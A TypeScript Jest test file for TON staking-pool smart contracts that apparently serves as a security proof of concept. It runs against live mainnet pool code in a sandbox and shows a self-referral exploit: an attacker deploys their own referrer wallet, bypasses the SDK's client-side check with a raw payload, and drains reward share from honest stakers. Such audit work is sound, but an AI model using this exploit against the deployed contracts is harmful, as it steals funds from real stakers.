import { Blockchain, SandboxContract, SendMessageResult, TreasuryContract, printTransactionFees, createShardAccount } from '@ton/sandbox';
import { Address, Cell, Dictionary, Transaction, TransactionComputeVm, beginCell, storeCurrencyCollection, toNano } from '@ton/core';
import { LockPeriodsValue, RewardJettonsValue, StakingPool, StakingPoolConfig, stakingPoolConfigToCell, stakingPoolInitedData } from '../wrappers/StakingPool';
import { StakeWallet, StakeWalletConfig, userRewardsDictValueParser } from '../wrappers/StakeWallet';
import { ReferrerWallet, ReferrerWalletConfig, rewardsRequestDictValueParser, referrerWalletPoolDictValueParser } from '../wrappers/ReferrerWallet';
import { InviteeWallet, InviteeWalletConfig } from '../wrappers/InviteeWallet';
import { StakingPoolUninited, StakingPoolUninitedConfig, stakingPoolUninitedConfigToCell } from '../wrappers/StakingPoolUninited';
import '@ton/test-utils';
import { compile } from '@ton/blueprint';
import { JettonMinter as JettonMinterDefault } from '../wrappers/JettonMinterDefault';
import { JettonWallet } from '../wrappers/JettonWallet';
import { findTransactionRequired, randomAddress } from '@ton/test-utils';
import { Addresses, AddrList, Dividers, Gas, OpCodes } from '../wrappers/imports/constants';
import { sign, KeyPair, keyPairFromSeed, getSecureRandomBytes } from '@ton/crypto';
import { generateKeyPair } from 'crypto';
import * as fs from 'fs';
import * as path from 'path';
import { compileFunc } from 'func-js-011';


jest.setTimeout(180000);

export function collectCellStats(cell: Cell, visited:Array<string>, skipRoot: boolean = false) {
    let bits  = skipRoot ? 0 : cell.bits.length;
    let cells = skipRoot ? 0 : 1;
    let hash = cell.hash().toString();
    if (visited.includes(hash)) {
        // We should not account for current cell data if visited
        return {cells: 0, bits: 0};
    }
    else {
        visited.push(hash);
    }
    for (let ref of cell.refs) {
        let r = collectCellStats(ref, visited);
        cells += r.cells;
        bits += r.bits;
    }
    return {bits: bits, cells: cells};
}


describe('StakingPool', () => {
    let jettonMinterDefaultCode: Cell;
    let jettonWalletCode: Cell;
    let stakingPoolUninitedCode: Cell;
    let stakingPoolCode: Cell;
    let stakeWalletCode: Cell;
    let referrerWalletCode: Cell;
    let inviteeWalletCode: Cell;

    const CALCULATE_GAS = false;
    const nowSetting = 2000000000;

    beforeAll(async () => {
        jettonMinterDefaultCode = await compile("JettonMinterDefault");
        jettonWalletCode = await compile("JettonWallet")
        stakingPoolUninitedCode = await compile('StakingPoolUninited');
        stakingPoolCode = await compile('StakingPool');
        // EX-283 fresh live pool code at masterchain seqno ~115097k: hash 272fb307...
        const liveCodeHex = JSON.parse(fs.readFileSync('/tmp/opencode/w3g30/tonapi_pool.json','utf8')).code;
        const liveCell = Cell.fromBoc(Buffer.from(liveCodeHex,'hex'))[0];
        console.log('LIVE_POOL_CODE_HASH', liveCell.hash().toString('hex'));
        stakingPoolCode = liveCell;
        stakeWalletCode = await compile('StakeWallet');
        referrerWalletCode = await compile('ReferrerWallet');
        inviteeWalletCode = await compile('InviteeWallet');
    });

    let blockchain: Blockchain;

    let poolAdmin: SandboxContract<TreasuryContract>;
    let poolCreator: SandboxContract<TreasuryContract>;
    let stakingPool: SandboxContract<StakingPool>;

    let referrer: SandboxContract<TreasuryContract>;
    let refStakeWallet: SandboxContract<StakeWallet>;
    let refStakeWalletConfig: StakeWalletConfig;
    let referrerWallet: SandboxContract<ReferrerWallet>;

    let invitees: Array<SandboxContract<TreasuryContract>> = [];
    let inviteeWallets: Array<SandboxContract<InviteeWallet>> = [];
    let referrerWallets: Array<SandboxContract<ReferrerWallet>> = [];
    let stakeWallets: Array<SandboxContract<StakeWallet>> = [];

    let jettonMinterDefault: SandboxContract<JettonMinterDefault>;

    let poolLockWallet: SandboxContract<JettonWallet>;
    let refLockWallet: SandboxContract<JettonWallet>;
    let inviteeLockWallets: Array<SandboxContract<JettonWallet>> = [];
    let creatorLockWallet: SandboxContract<JettonWallet>;

    let jettonMinterDefault2: SandboxContract<JettonMinterDefault>;
    let poolRewardsWallet: SandboxContract<JettonWallet>;
    let refRewardsWallet: SandboxContract<JettonWallet>;
    let inviteeRewardsWallets: Array<SandboxContract<JettonWallet>> = [];
    let creatorRewardsWallet: SandboxContract<JettonWallet>;
    let adminRewardsWallet: SandboxContract<JettonWallet>;
    let referrerRewardsWallet: SandboxContract<JettonWallet>;
    
    let stakingPoolConfig: StakingPoolConfig;
    let referrerWalletConfig: ReferrerWalletConfig;
    let inviteeWalletConfigs: Array<InviteeWalletConfig>;
    let stakeWalletConfigs: Array<StakeWalletConfig>;


    let rewardsJettonMinters: Array<SandboxContract<JettonMinterDefault>> = [];
    let creatorRewardsWallets: Array<SandboxContract<JettonWallet>> = [];

    let rewardJettonsList: AddrList;
    let transactionRes: SendMessageResult;

    
    beforeEach(async () => {
        const mainnetCfg = fs.readFileSync(path.join(process.cwd(), 'tests/fixtures/mainnet_config.b64'), 'utf8').trim();
        blockchain = await Blockchain.create({ config: Cell.fromBase64(mainnetCfg) });
        blockchain.now = nowSetting;
        
        poolAdmin = await blockchain.treasury('poolAdmin');
        poolCreator = await blockchain.treasury('poolCreator');
        referrer = await blockchain.treasury('user1');
        invitees = [];
        inviteeWallets = [];
        inviteeWalletConfigs = [];
        for (let i = 2; i < 5; i++) {
            invitees.push(await blockchain.treasury(`user${i}`));
            inviteeWallets.push(await blockchain.openContract(InviteeWallet.createFromConfig(invitees[i - 2].address, inviteeWalletCode)));
        }
        
        stakingPool = blockchain.openContract(new StakingPool(Address.parse('EQCqXC2ctGm-y4dDEseavJ2mwuZMksEI_jGi8msA2BNM19Br')));

        jettonMinterDefault = blockchain.openContract(JettonMinterDefault.createFromConfig({admin: poolAdmin.address, content: Cell.EMPTY, wallet_code: jettonWalletCode}, jettonMinterDefaultCode));
        await jettonMinterDefault.sendMint(poolAdmin.getSender(), referrer.address, toNano(1000), toNano("0.2"), toNano("0.5"));
        for (let invitee of invitees) {
            await jettonMinterDefault.sendMint(poolAdmin.getSender(), invitee.address, toNano(1000), toNano("0.2"), toNano("0.5"));
        }
        refLockWallet = blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault.getWalletAddress(referrer.address)));
        inviteeLockWallets = [];
        for (let invitee of invitees) {
            inviteeLockWallets.push(blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault.getWalletAddress(invitee.address))));
        }

        creatorLockWallet = blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault.getWalletAddress(poolCreator.address)));
        poolLockWallet = blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault.getWalletAddress(stakingPool.address)));
        jettonMinterDefault2 = blockchain.openContract(JettonMinterDefault.createFromConfig({admin: poolAdmin.address, content: beginCell().storeUint(0, 32).endCell(), wallet_code: jettonWalletCode}, jettonMinterDefaultCode));
        // await jettonMinterDefault2.sendMint(poolAdmin.getSender(), user1.address, toNano(1000), toNano("0.2"), toNano("0.5"));
        await jettonMinterDefault2.sendMint(poolAdmin.getSender(), poolCreator.address, toNano(1000), toNano("0.2"), toNano("0.5"));
        refRewardsWallet = blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault2.getWalletAddress(referrer.address)));
        inviteeRewardsWallets = [];
        for (let invitee of invitees) {
            inviteeRewardsWallets.push(blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault2.getWalletAddress(invitee.address))));
        }
        creatorRewardsWallet = blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault2.getWalletAddress(poolCreator.address)));
        poolRewardsWallet = blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault2.getWalletAddress(stakingPool.address)));
        adminRewardsWallet = blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault2.getWalletAddress(poolAdmin.address)));
        referrerRewardsWallet = blockchain.openContract(JettonWallet.createFromAddress(await jettonMinterDefault2.getWalletAddress(referrer.address)));

        /////////////////////////////////////////////////////////////////////////////////////////////////////////////////

        let lockPeriods: Dictionary<number, LockPeriodsValue> = Dictionary.empty();
        let minterAddr1 = randomAddress(0);
        let minterAddr2 = randomAddress(0);
        let minterAddr3 = randomAddress(0);
        lockPeriods.set(60, {curTvl: 0n, tvlLimit: 200000n, rewardMultiplier: 1 * Dividers.REWARDS_DIVIDER, depositCommission: Math.round(0.2 * Number(Dividers.COMMISSION_DIVIDER)), unstakeCommission: Math.round(0.1 * Number(Dividers.COMMISSION_DIVIDER)), minterAddress: minterAddr1});
        lockPeriods.set(120, {curTvl: 0n, tvlLimit: 200000n, rewardMultiplier: 2 * Dividers.REWARDS_DIVIDER, depositCommission: Math.round(0.2 * Number(Dividers.COMMISSION_DIVIDER)), unstakeCommission: Math.round(0.1 * Number(Dividers.COMMISSION_DIVIDER)), minterAddress: minterAddr2});
        lockPeriods.set(60 * 60 * 24, {curTvl: 0n, tvlLimit: 1000000n, rewardMultiplier: 10, depositCommission: Math.round(0.2 * Number(Dividers.COMMISSION_DIVIDER)), unstakeCommission: Math.round(0.1 * Number(Dividers.COMMISSION_DIVIDER)), minterAddress: minterAddr3});
        let whitelist: AddrList = Dictionary.empty();
        stakingPoolConfig = {
            inited: false,
            poolId: 1n,
            factoryAddress: poolAdmin.address,
            adminAddress: poolAdmin.address,
            creatorAddress: poolCreator.address,
            stakeWalletCode: stakeWalletCode,
            lockWalletAddress: jettonMinterDefault.address, // will send `op::take_wallet_address` to staking_pool.fc
            minDeposit: 200n,
            maxDeposit: 200000n,
            tvl: 0n,
            tvlWithMultipliers: 0n,
            rewardJettons: Dictionary.empty(),
            lockPeriods: lockPeriods,
            whitelist: whitelist,
            unstakeFee: toNano("0.3"),
            collectedCommissions: 0n,
            rewardsCommission: BigInt(0.05 * Number(Dividers.COMMISSION_DIVIDER)),
        }

        // Pool is deployed at the REAL factory-derived address (factoryAddress = mainnet factory),
        // so inject an initialized pool account matching the on-chain state (factory init tx
        // would be sent by the mainnet factory address, which is not a test treasury).
        const realLockWalletAddress = await jettonMinterDefault.getWalletAddress(stakingPool.address);
        const initedConfig = { ...stakingPoolConfig, inited: true, lockWalletAddress: realLockWalletAddress };
        await blockchain.setShardAccount(stakingPool.address, createShardAccount({
            address: stakingPool.address,
            code: stakingPoolCode,
            data: stakingPoolInitedData(initedConfig),
            balance: toNano('1'),
        }));
        stakingPoolConfig = await stakingPool.getStorageData();
        expect(stakingPoolConfig.inited).toBeTruthy();
        expect(stakingPoolConfig.lockWalletAddress.toString()).toEqual(realLockWalletAddress.toString());
    
        /////////////////////////////////////////////////////////////////////////////////////////////////////////////////        
        
        // Add reward jetton
        rewardJettonsList = Dictionary.empty();

        rewardJettonsList.set(poolRewardsWallet.address, false)

        transactionRes = await stakingPool.sendAddRewardJettons(poolCreator.getSender(), rewardJettonsList);
        expect(transactionRes.transactions).toHaveTransaction({
            from: poolCreator.address,
            to: stakingPool.address,
            op: OpCodes.ADD_REWARD_JETTONS,
            success: true
        });

        // Add rewards
        let rewardsToAdd = 100000n;
        let rewardsCommission = rewardsToAdd * stakingPoolConfig.rewardsCommission / Dividers.COMMISSION_DIVIDER;
        let distributionPeriod = 1000
       
        transactionRes = await creatorRewardsWallet.sendTransfer(
            poolCreator.getSender(), rewardsToAdd + rewardsCommission, stakingPool.address, poolCreator.address, Gas.ADD_REWARDS,
            StakingPool.addRewardsPayload(blockchain.now, blockchain.now + distributionPeriod)
        );
        
        let poolRewardsBalance = await poolRewardsWallet.getJettonBalance();
        let adminRewardsBalance = await adminRewardsWallet.getJettonBalance();
        expect(poolRewardsBalance).toEqual(rewardsToAdd); // 100000n
        expect(adminRewardsBalance).toEqual(rewardsCommission); // 50000n

        // fund pool with TON so it can deploy invitee/stake wallets during tests
        await poolAdmin.send({ to: stakingPool.address, value: toNano('5') });

    });

    it('code hash equivalence: func-js 0.11 compile of source matches deployed mainnet code hashes', async () => {
        function walk(dir: string, base: string = ''): Record<string, string> {
            const out: Record<string, string> = {};
            for (const f of fs.readdirSync(dir, { withFileTypes: true })) {
                const p = path.join(dir, f.name);
                const r = base ? base + '/' + f.name : f.name;
                if (f.isDirectory()) Object.assign(out, walk(p, r));
                else if (/\.(fc|func)$/.test(f.name)) out[r] = fs.readFileSync(p, 'utf8');
            }
            return out;
        }
        const sources = walk(process.cwd());
        async function hashOf(target: string) {
            const res = await compileFunc({ targets: [target], sources });
            if (res.status === 'error') throw new Error(res.message);
            return Cell.fromBoc(Buffer.from(res.codeBoc, 'base64'))[0].hash().toString('hex');
        }
        // On-chain code hashes (pinned masterchain block, discovery workdir):
        // pool 259 TLOFT-USDT EQATFGZdM55P59eEiSAttX1cXrvVsSHuUIb_H5tA0DWJ2DH2
        expect(await hashOf('contracts/staking_pool/main.fc')).toEqual('d97ee5f015835386c57745a27ec56c12f10b9d2884b8585bf6de4a93bb6d4780');
        expect(await hashOf('contracts/stake_wallet/main.fc')).toEqual('6e232dc9d1d693801cea1d8910436747d13fa9a1dd82b04d9ebd188ff8a6e3fb');
        expect(await hashOf('contracts/referrer_wallet/main.fc')).toEqual('0f79b3d9731534f59b2e4a8845ccdc60653de25b2b3e7539c99864ef982bf59e');
        expect(await hashOf('contracts/invitee_wallet/main.fc')).toEqual('321291d3b4f8ac60c39297901493b9eff875a2ba0aac0b34f27b9f0c8d11e344');
    });

    it('PoC: self-referral is accepted on-chain and double-dips staker rewards at other stakers expense', async () => {
        const attacker = invitees[0];
        const honest = invitees[1];
        const lockPeriod = 120; // 2x multiplier in beforeEach config
        const stakeAmount = 40000n;
        const commission = 8000n; // 2000 bps deposit commission in beforeEach config
        const net = stakeAmount - commission; // 32000
        const weight = net * 2n; // 64000
        const revenueShare = 2000; // 20% (live referrer wallets use 0x7d0 = 2000 bps)
        const refWeight = weight * BigInt(revenueShare) / 10000n; // 12800

        // ---- Deploy attacker's own initialized ReferrerWallet directly at the derived address.
        // In production any user obtains this state permissionlessly via the documented
        // "Deploy referrer wallet" button (0.1 GRAM gas); frontend/SDK blocks self-referral
        // client-side only. We inject the post-initialization storage state.
        const selfRefCfg = {
            ownerAddress: attacker.address,
            revenueShare: revenueShare,
            poolsDict: Dictionary.empty(Dictionary.Keys.Uint(32), referrerWalletPoolDictValueParser()),
            inviteeWalletCode: inviteeWalletCode,
        };
        const selfRef = blockchain.openContract(ReferrerWallet.createFromConfig(selfRefCfg, referrerWalletCode));
        const initData = beginCell()
            .storeAddress(attacker.address)
            .storeUint(revenueShare, 16)
            .storeDict(Dictionary.empty(Dictionary.Keys.Uint(32), referrerWalletPoolDictValueParser()))
            .storeRef(inviteeWalletCode)
            .endCell();
        await blockchain.setShardAccount(selfRef.address, createShardAccount({
            address: selfRef.address,
            code: referrerWalletCode,
            data: initData,
            balance: toNano('1'),
        }));
        const selfRefData = await selfRef.getStorageData();
        expect(selfRefData.ownerAddress.toString()).toEqual(attacker.address.toString());
        expect(selfRefData.revenueShare).toEqual(revenueShare);

        // ---- Honest staker stakes without any referrer
        const honestStakeWallet = blockchain.openContract(StakeWallet.createFromAddress(
            (await stakingPool.getWalletAddress(honest.address, lockPeriod))!!
        ));
        let res = await inviteeLockWallets[1].sendTransfer(
            honest.getSender(), stakeAmount, stakingPool.address, honest.address, Gas.STAKE_JETTONS,
            StakingPool.stakePayload(lockPeriod)
        );
        expect(res.transactions).toHaveTransaction({ from: honestStakeWallet.address, to: honest.address, op: OpCodes.EXCESSES, success: true });

        // top up pool for gas (as pools normally hold some TON)
        await poolAdmin.send({ to: stakingPool.address, value: toNano('0.3') });
        // ---- Attacker stakes with referrer = attacker themselves (raw payload bypasses SDK's 'self' filter)
        const attackerStakeWallet = blockchain.openContract(StakeWallet.createFromAddress(
            (await stakingPool.getWalletAddress(attacker.address, lockPeriod))!!
        ));
        res = await inviteeLockWallets[0].sendTransfer(
            attacker.getSender(), stakeAmount, stakingPool.address, attacker.address, Gas.STAKE_JETTONS,
            StakingPool.stakePayload(lockPeriod, attacker.address)
        );
        expect(res.transactions).toHaveTransaction({ from: attackerStakeWallet.address, to: attacker.address, op: OpCodes.EXCESSES, success: true });

        let poolCfg = await stakingPool.getStorageData();
        // Denom = honest weight + attacker weight + self-referrer weight
        expect(poolCfg.tvlWithMultipliers).toEqual(weight + weight + refWeight);
        const selfRefPoolInfo = (await selfRef.getStorageData()).poolsDict!!.get(1)!!;
        expect(selfRefPoolInfo.inviteesBalance).toEqual(refWeight);

        // ---- Accrue half the reward stream (500 of 1000 seconds => 50,000 reward jettons)
        blockchain.now!! += 500;
        const totalRewards = 50000n; // 100000 * 500 / 1000
        const honestWallet = inviteeRewardsWallets[1];
        const attackerWallet = inviteeRewardsWallets[0];
        const selfRefRewardsWallet = blockchain.openContract(JettonWallet.createFromAddress(
            await jettonMinterDefault2.getWalletAddress(selfRef.address)
        ));

        const rewardsToClaim = Dictionary.empty(Dictionary.Keys.Address(), Dictionary.Values.Bool());
        rewardsToClaim.set(poolRewardsWallet.address, false);
        const refRewardsToClaim = Dictionary.empty(Dictionary.Keys.Uint(32), Dictionary.Values.Dictionary(Dictionary.Keys.Address(), Dictionary.Values.Bool()));
        refRewardsToClaim.set(1, rewardsToClaim);

        await honestStakeWallet.sendClaimRewards(honest.getSender(), rewardsToClaim);
        await attackerStakeWallet.sendClaimRewards(attacker.getSender(), rewardsToClaim);
        const attackerStakeOnly = await attackerWallet.getJettonBalance();
        await selfRef.sendClaimRewards(attacker.getSender(), refRewardsToClaim);

        const honestGot = await honestWallet.getJettonBalance();
        const attackerTotal = await attackerWallet.getJettonBalance();
        const attackerRefGot = attackerTotal - attackerStakeOnly;
        const denom = weight + weight + refWeight;
        const expectedHonest = totalRewards * weight / denom;
        const expectedAttacker = totalRewards * (weight + refWeight) / denom;
        const expectedAttackerStake = totalRewards * weight / denom;
        const expectedRef = totalRewards * refWeight / denom;
        const noRefAttacker = totalRewards * weight / (weight + weight);
        const noRefHonest = totalRewards * weight / (weight + weight);
        const approx = (a: bigint, b: bigint, tol = 3n) => { const d = a > b ? a - b : b - a; expect(d <= tol).toBe(true); };

        // eslint-disable-next-line no-console
        console.log('SELF_REFERRAL_POC', {
            denom: denom.toString(),
            honestGot: honestGot.toString(),
            attackerStakeOnly: attackerStakeOnly.toString(),
            attackerRefGot: attackerRefGot.toString(),
            attackerTotal: attackerTotal.toString(),
            expectedHonest: expectedHonest.toString(),
            expectedAttacker: expectedAttacker.toString(),
            expectedAttackerStake: expectedAttackerStake.toString(),
            expectedRef: expectedRef.toString(),
            noRefAttacker: noRefAttacker.toString(),
            noRefHonest: noRefHonest.toString(),
            stolenFromHonest: (expectedAttacker - noRefAttacker).toString(),
        });

        expect(attackerRefGot).toBeGreaterThan(0n);
        approx(honestGot, expectedHonest);
        approx(attackerStakeOnly, expectedAttackerStake);
        approx(attackerRefGot, expectedRef);
        approx(attackerTotal, expectedAttacker);
        expect(attackerTotal).toBeGreaterThan(noRefAttacker + 1000n);
        expect(honestGot).toBeLessThan(noRefHonest - 1000n);
        // The extra amount comes out of honest stakers' pro-rata share of the fixed stream.
        approx(attackerTotal - noRefAttacker, noRefHonest - honestGot, 5n);
        approx(honestGot + attackerTotal, totalRewards, 5n);
    });

    it('property: for any honest stake H and self-referral stake A>0, attacker total > no-referral share', async () => {
        // Algebra reproducing the contract's muldiv accounting for r=2000bps, multiplier=2x.
        const r = 2000n, DIV = 10000n;
        const cases: Array<[bigint, bigint]> = [[32000n, 64000n], [10000n, 20000n], [64000n, 32000n], [12345n, 67890n], [10n, 20n]];
        for (const [H, W] of cases) {
            const R = 100000n;
            const noRef = R * W / (H + W);
            const withRef = R * (W + W * r / DIV) / (H + W + W * r / DIV);
            expect(withRef).toBeGreaterThan(noRef);
        }
        // 200 randomized positive cases (deterministic PRNG)
        let st = 0x12345678;
        const rnd = () => { st = (Math.imul(st, 1664525) + 1013904223) >>> 0; return st / 0x100000000; };
        for (let i = 0; i < 200; i++) {
            const H = BigInt(5 + Math.floor(rnd() * 10_000_000));
            const W = BigInt(5 + Math.floor(rnd() * 10_000_000));
            const R = BigInt(1 + Math.floor(rnd() * 1_000_000));
            const gain = (R * ((W + W * r / DIV))) / (H + W + W * r / DIV) - (R * W) / (H + W);
            expect(gain > 0n).toBe(true);
        }
    });
});
